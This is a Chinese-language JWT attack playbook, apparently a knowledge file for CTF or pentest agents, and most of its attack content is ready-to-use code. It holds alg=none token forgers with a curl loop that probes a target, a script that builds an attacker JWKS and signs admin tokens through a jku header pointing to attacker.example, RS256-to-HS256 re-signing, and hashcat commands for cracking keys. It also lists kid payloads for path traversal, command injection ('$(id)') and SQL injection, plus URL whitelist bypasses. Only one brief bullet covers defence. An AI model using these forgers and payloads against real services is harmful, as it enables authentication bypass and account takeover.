---
title: JWT 进阶攻击：头注入、算法混淆与密钥面
categories: ["web"]
topics: ["JWT", "算法混淆", "JWKS 注入", "kid 注入"]
signals: ["jku", "x5u", "kid", "alg", "HS256"]
load_when: 目标使用 JWT 做鉴权，需要伪造 token、爆破密钥或绕过算法/声明校验时
---

# JWT 进阶攻击：头注入、算法混淆与密钥面

> **适用版本**：JWS/JWT 通用（RFC 7515/7519）；不同库对 `jku`、`x5u`、`kid`、`alg` 的处理差异极大，结论以目标库版本实测为准。
> **最后更新**：2026-12-05
> **覆盖**：jku/x5u 头注入、kid 路径与命令注入、RS256→HS256 混淆、弱 HMAC 爆破、JWKS 污染、aud/iss/exp 校验缺陷。
> **参考**：RFC 7515 / 7519 / 7517 / 8725、jwt_tool、PortSwigger JWT 专题，见文末。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage
第一信号：请求头 `Authorization: Bearer eyJ...`、cookie 里的 `token`，或 URL 参数中的 `?jwt=`。三段以 `.` 分隔、每段 base64url（`-_` 而非 `+/`），头部必含 `alg`，通常带 `typ`。

五分钟命令清单：

```bash
TOK='eyJhbGciOiJSUzI1NiIsImtpZCI6ImsxIn0.eyJzdWIiOiJhbGljZSJ9.c2ln'
# 1) 解码头部与载荷（base64url）
python3 - "$TOK" <<'PY'
import base64, json, sys
h, p, s = sys.argv[1].split('.')
pad = lambda x: x + '=' * (-len(x) % 4)
for name, part in (('header', h), ('payload', p)):
    print(name, json.dumps(json.loads(base64.urlsafe_b64decode(pad(part))), ensure_ascii=False))
print('sig bytes:', len(base64.urlsafe_b64decode(pad(s))) if s else 0)
PY
# 2) 头部危险字段一览
echo "$TOK" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null | grep -Eo '"(alg|kid|jku|x5u|jwk|typ|zip)":[^,}]*'
# 3) alg=none 快速试探
python3 - "$TOK" <<'PY'
import base64, json, sys
h = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
p = sys.argv[1].split('.')[1]
print(h + '.' + p + '.')
PY
# 4) 弱 HMAC 字典爆破（HS256 才能爆）
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt --quiet
```

| 现象 | 推断 |
| --- | --- |
| 头部含 `jku` 或 `x5u` | 远程密钥注入：自建 JWKS 后用私钥签 |
| 头部含 `jwk`（内嵌公钥） | 部分库直接信任内嵌密钥，可自签即用 |
| `kid` 看起来像文件名/路径 | 路径穿越到空文件，或命令注入 |
| `alg` 为 RS256/ES256 且公钥可获取 | 算法混淆到 HS256 可行（需实测库） |
| 改 `exp` 后仍有效 | 过期校验缺失，票据可长期复用 |
| 改 `aud`/`iss` 后仍通过同一服务 | 声明校验缺失，可跨服务/跨环境复用 |
| 删签名（第三段留空）后仍 200 | `alg=none` 被接受或未验签 |
| 字典爆破秒出 | 弱 HMAC 密钥，可任意伪造 |

先做三个基线：原样重放、删签名重放、把 `sub` 改成不存在用户。三个结果决定后面主攻哪条路。

## 核心知识点

### 1. 三段结构与校验责任划分
- 头（算法声明）→ 载荷（声明集）→ 签名（对 `b64u(header) + "." + b64u(payload)` 的签名）。
- 关键点：**算法来自 token 自己**。如果服务端用头部 `alg` 选择验签函数，就同时把"用什么算法"和"用什么密钥"交给了攻击者。
- 安全实现应固定算法白名单、固定密钥来源，绝不从 token 里取。

### 2. jku / x5u 头注入
```json
{"alg":"RS256","typ":"JWT","kid":"k1","jku":"https://attacker.example/jwks.json"}
```
- 服务端取 `jku` → 下载 JWKS → 用 `kid` 匹配 `n`/`e` → 验证签名。只要允许任意域名，攻击者用自己私钥签的 token 就能通过。
- `x5u` 同理，只是给的是证书 URL（PEM/DER），证书里的公钥即验证密钥。
- 常见白名单绕过：`https://target.com@attacker.com/jwks.json`、`https://target.com.attacker.com/`、`https://attacker.com/?target.com`、反斜杠 `https://target.com\@attacker.com`、URL 编码的 `@`，以及 302 跳转到外部（需实测目标是否跟随跳转）。
- 还有一条更短的：头部直接内嵌 `jwk`，部分库（含历史版本）会直接用它验签。

### 3. kid 的路径与命令注入
- 路径拼接：`kid: "../../../../../../dev/null"` → 读出空内容当 HMAC 密钥 → 用空密钥签 HS256。
- 也可指向已知内容的文件（`/proc/self/environ`、`/etc/hostname`、上传的图片）作为"密钥"，只要能读到明文可控内容即可。
- 命令注入：`kid: "key1|id"`、`kid: "$(id)"`，当实现里是 `subprocess`/`os.system` 拼接取密钥时成立（需实测）。
- SQL 注入：`kid: "x' UNION SELECT 'knownsecret'-- -"`，取密钥的查询被拼接时成立。
- 判定方法：`kid` 里塞 `../../etc/passwd`、`|sleep 5`、单引号，看响应时间与报错差异。

### 4. 算法混淆：RS256 ↔ HS256 与 alg=none
```bash
# 用公钥 PEM 作为 HMAC 密钥重签（python）
python3 - <<'PY'
import jwt, requests
pub = open('pub.pem','rb').read()          # 目标暴露的 RSA 公钥
tok = jwt.encode({'sub':'admin','role':'admin'}, pub, algorithm='HS256')
print(tok)
PY
```
- 原理：RS256 验签需要公钥，HS256 验签需要共享密钥。若库按 `alg` 动态选函数，公钥就被当成 HMAC 密钥。
- 字节形态很关键：PEM（含头尾与换行）、SPKI DER、PKCS1 DER 结果完全不同，必须试到与目标读取方式一致（需实测）。
- `alg=none` 族：`none`、`None`、`NONE`、`nOnE`；有的实现要求第三段为空，有的允许任意串。大小写变体常能绕过黑名单。

### 5. 弱 HMAC 爆破与密钥面
- `hashcat -m 16500`（JWT）或 `john --format=HMAC-SHA256`；先试项目名、环境名、`secret`、`changeme`、`supersecret`。
- 密钥可能就写在 `.env`、`config.js`、前端打包产物、`.well-known/jwks.json` 的错误信息里。
- 拿到密钥后可任意伪造，注意同时伪造 `exp`、`iat`、`aud`、`iss` 以匹配目标校验。

### 6. aud / iss / exp / nbf 校验缺陷与 JWKS 污染
- `exp` 用秒还是毫秒、是否接受字符串、是否允许 `exp` 缺失。
- `aud` 可能是字符串或数组；`iss` 尾部斜杠、大小写、`http` vs `https` 的宽松比较。
- `nbf` 未校验 → 可发未来才生效的 token（用于绕过短时窗口）。
- JWKS 污染：`jku` 指向自己的 JWKS 并提供多个 `kid`，或用同一 `kid` 覆盖缓存；有些实现缓存 JWKS 且不区分来源，一次污染长期有效。
- 校验顺序缺陷：先按 `kid` 取密钥再验签，`kid` 不存在时回退到默认密钥（常见于自研实现）。

## 攻击链与解题流程

### Step 1 解码与基线重放
**目的**：确认 token 结构与校验的宽严，拿到可重复样本。
**命令**：
```bash
python3 - "$TOK" <<'PY'
import base64, json, sys
pad = lambda x: x + '=' * (-len(x) % 4)
h, p, s = sys.argv[1].split('.')
print(json.loads(base64.urlsafe_b64decode(pad(h))))
print(json.loads(base64.urlsafe_b64decode(pad(p))))
PY
```
**前提**：能抓到一次有效请求；有可区分的受保护端点。
**失败分支**：解码报错 → 可能是 JWE（五段）或压缩 JWT（`zip` 头），换工具链。

### Step 2 探测算法与密钥来源
**目的**：判断走 none、混淆、还是爆破。
**命令**：先发 `alg=none` 变体；再试 HS256+公钥；并行跑 hashcat。
**前提**：知道 `alg` 原值；有公钥（`/.well-known/jwks.json`、TLS 证书、源码泄露）。
**失败分支**：none 被拒且无法爆破 → 转 `kid` 注入或 `jku` 注入。

### Step 3 构造外部密钥（jku/x5u/jwk）
**目的**：让自己的私钥成为服务端认可的验证密钥。
**命令**：起一个静态 `jwks.json`（见工具节脚本），把 `jku` 指过去，用对应私钥签 RS256。
**前提**：目标会拉取外部 URL；出网可达（可用内网可访问地址或 DNS 重绑定）。
**失败分支**：白名单限制域名 → 试 `@`、反斜杠、302、以及目标自身域名下的可控路径（如上传点）。

### Step 4 爆破或猜解 HMAC 密钥
**目的**：在 HS256 场景下拿到签名密钥。
**命令**：
```bash
hashcat -m 16500 jwt.txt rockyou.txt -r rules/best64.rule
john jwt.txt --wordlist=rockyou.txt --format=HMAC-SHA256
```
**前提**：token 确实是 HS256。
**失败分支**：跑完无果 → 密钥是随机的，回到 jku/kid 路线。

### Step 5 伪造声明并验证落地
**目的**：确认伪造 token 被业务接受，而不只是验签通过。
**命令**：`curl -s -H "Authorization: Bearer $NEW" https://target/api/me`
**前提**：知道目标用于授权的 claim（`sub`/`role`/`scope`/`uid`）。
**失败分支**：`/api/me` 返回旧用户 → 服务端有 token 与 session 的绑定，或另有 `jti` 黑名单。

## 常见变体与绕过
- `alg` 为数组或非法类型，触发库的类型混淆分支。
- 重复 claim：JSON 里写两个 `role`，不同解析器取首个/末个，可绕过前置校验。
- `kid` 指向 `/dev/null`、`/proc/self/environ`、上传目录中的可控文件。
- `jku` 指向本地文件（`file://`）或内网地址，形成 SSRF + 密钥注入组合。
- JWKS 中放多个密钥，用不同 `kid` 探测服务端实际选哪个。
- ES256/HS256 混淆：把 ECDSA 公钥（x/y 坐标）当 HMAC 密钥。
- 长度扩展/签名拼接：JWS 的 `b64=false`（RFC 7797）在少数库中被接受，可改载荷不改签名。
- 压缩 JWT（`zip: DEF`）用于放大载荷，个别实现对解压后的 claim 校验有缺口。
- 双 token 混用：拿 `id_token` 当 `access_token` 用，或反过来的受众错配。
- header 注入：`kid`/`jku` 含换行或超长值导致解析异常，落到默认分支。
- 时钟偏移利用：`exp` 只差几十秒时，本地与服务器时区/精度差异可延寿。
- 黑名单绕过：只拦 `alg=none` 字面量时，用 `None`、`NONE`、`nOnE`。

## 工具与脚本模板
### 依赖与版本
| 组件 | 用途 | 版本/获取 |
| --- | --- | --- |
| python3 | 脚本化改头/重签 | 系统自带 |
| PyJWT | 签发与验证（注意会对 `alg` 做限制） | `pip install pyjwt`，版本需实测 |
| cryptography | 生成 RSA 密钥、签 RS256 | `pip install cryptography` |
| jwt_tool | 一把梭：解码、none、混淆、爆破 | https://github.com/ticarpi/jwt_tool |
| hashcat | `-m 16500` 爆 HMAC 密钥 | 需 GPU/CPU 后端，版本需实测 |
| john | `--format=HMAC-SHA256` 备选 | 发行版自带 |
| jwt.io | 在线解码与手工改签 | 仅用于非敏感数据 |

### 命令：一句话跑通 none 与混淆
```bash
# alg=none 变体清单
python3 - "$TOK" <<'PY'
import base64, json, sys
p = sys.argv[1].split('.')[1]
for alg in ('none', 'None', 'NONE', 'nOnE'):
    h = base64.urlsafe_b64encode(json.dumps({'alg': alg, 'typ': 'JWT'}).encode()).rstrip(b'=').decode()
    print(alg, '->', h + '.' + p + '.')
PY
# 批量验证哪个变体被接受
for t in $(python3 - "$TOK" <<'PY'
import base64, json, sys
p = sys.argv[1].split('.')[1]
for alg in ('none','None','NONE'):
    h = base64.urlsafe_b64encode(json.dumps({'alg': alg}).encode()).rstrip(b'=').decode()
    print(h + '.' + p + '.')
PY
); do
  code=$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $t" https://target/api/me)
  echo "$code  $t"
done
```

### 脚本模板：生成攻击者 JWKS 并签发 RS256
```python
#!/usr/bin/env python3
# jku_forge.py —— 生成 jwks.json，并用其私钥签发带 jku 头的 RS256 token
import base64, json, time
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa

b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
nums = key.public_key().public_numbers()
jwks = {"keys": [{"kty": "RSA", "kid": "k1", "use": "sig", "alg": "RS256",
                  "n": b64u(nums.n.to_bytes((nums.n.bit_length() + 7) // 8, "big")),
                  "e": b64u(nums.e.to_bytes((nums.e.bit_length() + 7) // 8, "big"))}]}
open("jwks.json", "w").write(json.dumps(jwks))
header = {"alg": "RS256", "typ": "JWT", "kid": "k1",
          "jku": "https://attacker.example/jwks.json"}
payload = {"sub": "admin", "role": "admin",
           "iat": int(time.time()), "exp": int(time.time()) + 3600}
signing_input = b64u(json.dumps(header).encode()) + "." + b64u(json.dumps(payload).encode())
sig = key.sign(signing_input.encode(), padding.PKCS1v15(), hashes.SHA256())
print(signing_input + "." + b64u(sig))
```

## 易错点与验证
| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用了 base64 而非 base64url | 解码失败或签名不匹配 | 先 `tr '_-' '/+'` 并补齐 `=` |
| 改了载荷但 payload 里含非 ASCII | 重新编码后签名对不上 | 统一 `ensure_ascii=False` + UTF-8 编码 |
| 用公钥的 DER 当 HMAC 密钥 | 混淆失败，始终 401 | 分别试 PEM、SPKI DER、PKCS1 DER |
| 以为 200 就是成功 | 返回的是公开接口 | 检查响应体里的 `sub`/`uid` |
| 忽略 `exp`/`iat` | 伪造 token 立刻过期 | 每次都重算时间戳，不留旧值 |
| 爆破用的是截断的 token | hashcat 报格式错误 | 用完整三段，第三段不能省 |
| `kid` 路径穿越后密钥为空 | 签名通过但库要求非空密钥 | 换 `/etc/hostname` 等非空可控文件 |
| JWKS 起了但 http 访问不通 | 服务端拉取超时，回退默认密钥 | 在服务端可达网段起服务，或用已有上传点托管 |

## 进阶方向
- JWKS 轮换与缓存：理解 `kid` 生命周期，寻找窗口期内的密钥残留。
- OIDC 的 `id_token` 与 `access_token` 混用，以及 `azp`、`nonce`、`at_hash` 校验缺口。
- 与 SSRF 组合：`jku` 指向内网元数据服务或可控对象存储。
- 密钥泄露面：`.git`、sourcemap、前端 bundle、CI 变量、错误堆栈。
- 自研实现审计：搜索 `jwt.decode`、`verify(`、`algorithms=` 的调用点，看是否把 `algorithms` 交给 token 决定。
- 防御视角：固定算法白名单、固定密钥、校验 `aud`/`iss`/`exp`/`jti`、拒绝 `jku`/`x5u`/`jwk` 头、限制 `kid` 为白名单 ID。

## 参考来源
1. RFC 7519 JSON Web Token (JWT) — https://www.rfc-editor.org/rfc/rfc7519（访问于 2026-12-05）
2. RFC 7515 JSON Web Signature (JWS) — https://www.rfc-editor.org/rfc/rfc7515（访问于 2026-12-05）
3. RFC 7517 JSON Web Key (JWK) — https://www.rfc-editor.org/rfc/rfc7517（访问于 2026-12-05）
4. RFC 8725 JWT Best Current Practices — https://www.rfc-editor.org/rfc/rfc8725（访问于 2026-12-05）
5. jwt_tool — https://github.com/ticarpi/jwt_tool（访问于 2026-12-05）
6. PortSwigger JWT 专题 — https://portswigger.net/web-security/jwt（访问于 2026-12-05）
7. jwt.io Debugger — https://jwt.io/（访问于 2026-12-05）
8. Auth0: JSON Web Key Sets — https://auth0.com/docs/secure/tokens/json-web-tokens/json-web-key-sets（访问于 2026-12-05）
9. HackTricks: Hacking JWT — https://book.hacktricks.wiki/en/pentesting-web/hacking-jwt-json-web-tokens.html（访问于 2026-12-05）
